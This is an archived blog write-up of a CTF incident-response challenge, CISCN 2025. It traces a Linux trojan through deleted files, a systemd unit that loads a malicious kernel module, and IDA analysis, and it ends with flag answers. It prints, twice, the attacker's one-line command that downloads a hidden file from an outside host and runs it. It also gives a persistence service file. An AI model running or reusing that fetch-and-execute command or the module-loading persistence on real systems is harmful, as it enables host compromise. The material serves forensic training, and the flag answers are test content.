---
title: CISCN2025长城杯半决赛 应急响应复现
author: Himekawa
blog_name: Himekawaの小屋
blog_url: https://himekawa.top/
source_url: https://himekawa.top/2025/03/ccb2025-forensics
published_at: '2025-03-31'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- CTF
- WP
- 取证
- CISCN
summary: ISW-1 小路是一名网络安全网管，据反映发现公司主机上有异常外联信息，据回忆前段时间执行过某些更新脚本（已删除），现在需要协助小路同学进行网络安全应急响应分析，查找木马，进一步分析，寻找攻击源头，获取攻击者主机权限获取 flag
  文件。 题目 1：找出主机上木马回连的主控端服务器 IP 地址[不定时(3~5 分钟)周...
license: 版权归原作者所有
content_hash: sha256:51a5a3e90871717a3eafa7c9067d214364da657c9d847ba84e4c0d9e04e50b00
---

> **原文标题**：CISCN2025长城杯半决赛 应急响应复现
> **作者 / 博客**：Himekawa（[Himekawaの小屋](https://himekawa.top/)）
> **原文链接**：<https://himekawa.top/2025/03/ccb2025-forensics>
> **发布日期**：2025-03-31 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

### ISW-1

小路是一名网络安全网管，据反映发现公司主机上有异常外联信息，据回忆前段时间执行过某些更新脚本（已删除），现在需要协助小路同学进行网络安全应急响应分析，查找木马，进一步分析，寻找攻击源头，获取攻击者主机权限获取 flag 文件。

题目 1：找出主机上木马回连的主控端服务器 IP 地址[不定时(3~5 分钟)周期性]，并以 flag{MD5}形式提交，其中 MD5 加密目标的原始字符串格式 IP:port。

下载镜像，使用 R-Studio 打开

在`/home/ubuntu`目录下可以看到被删除的`1.txt`文件

```
wget –quiet http://mirror.unknownrepo.net/f/l/a/g/system_upgrade -O /tmp/.system_upgrade && chmod +x /tmp/.system_upgrade && /tmp/.system_upgrade
```

联想背景中提及的更新操作，再翻看`.viminfo`查看命令模式下执行的历史命令，可以看到以下文件被更新

```
/etc/systemd/system/system-upgrade.service
/etc/netplan/01-netcfg.yaml
```

`/etc/systemd/system/system-upgrade.service`

```
[Unit]
Description=system-upgrade
After=multi-user.target
[Service]
Type=forking
ExecStart=/sbin/insmod /lib/modules/5.4.0-84-generic/kernel/drivers/system/system-upgrade.ko
[Install]
WantedBy=multi-user.target
```

`/etc/netplan/01-netcfg.yaml`

```yaml
network:
    ethernets:
        ens33:
            dhcp4: no
            dhcp6: no
            addresses: [192.168.57.210/24]
            gateway4: 192.168.57.2
            nameservers:
                addresses: [192.168.57.2, 8.8.8.8, 114.114.114.114]
    version: 2
```

发现内核文件`/lib/modules/5.4.0-84-generic/kernel/drivers/system/system-upgrade.ko`更新

找到并恢复该文件，用 IDA 打开

![20250406223655-2025-04-06-22-36-56](https://img1-1333366303.cos.ap-shanghai.myqcloud.com/img/20250406223655-2025-04-06-22-36-56.png)

程序的符号表被混淆，但仍然可以找到主函数`ULRYvXzICzy880dO()`

![20250406224838-2025-04-06-22-48-39](https://img1-1333366303.cos.ap-shanghai.myqcloud.com/img/20250406224838-2025-04-06-22-48-39.png)

故 ip:port 为

```
192.168.57.203:4948
```

MD5 后结果为

```
59110f555b5e5cd0a8713a447b082d63
```

### ISW-2

题目 2：找出主机上驻留的远控木马文件本体，计算该文件的 MD5, 结果提交形式： flag{md5}

继续分析`system-upgrade.ko`，查找字符串

![20250406225348-2025-04-06-22-53-48](https://img1-1333366303.cos.ap-shanghai.myqcloud.com/img/20250406225348-2025-04-06-22-53-48.png)

可发现下载执行的木马文件`/tmp/systemd-agentd`，恢复后对其 MD5（7-zip）

### ISW-3

题目 3：找出主机上加载远控木马的持久化程序（下载者），其功能为下载并执行远控木马，计算该文件的 MD5, 结果提交形式：flag{MD5}。

下载者就是`system-upgrade.ko`，对其 MD5 即可

### ISW-4

题目 4：查找题目 3 中持久化程序（下载者）的植入痕迹，计算持久化程序植入时的原始名称 MD5（仅计算文件名称字符串 MD5），并提交对应 flag{MD5}。

还是`1.txt`

```
wget –quiet http://mirror.unknownrepo.net/f/l/a/g/system_upgrade -O /tmp/.system_upgrade && chmod +x /tmp/.system_upgrade && /tmp/.system_upgrade
```

也就是`/tmp/.system_upgrade`

```
78edba7cbd107eb6e3d2f90f5eca734e
```

### ISW-5

题目 5：分析题目 2 中找到的远控木马，获取木马通信加密密钥, 结果提交形式：flag{通信加密密钥}。

在 IDA 查看`systemd-agentd`，可找到`unk_4BEFFD`，交叉引用追踪到`sub_405EC9`对`0x69`逐字节异或可得

```
ThIS_1S_th3_S3cR3t_fl@g
```
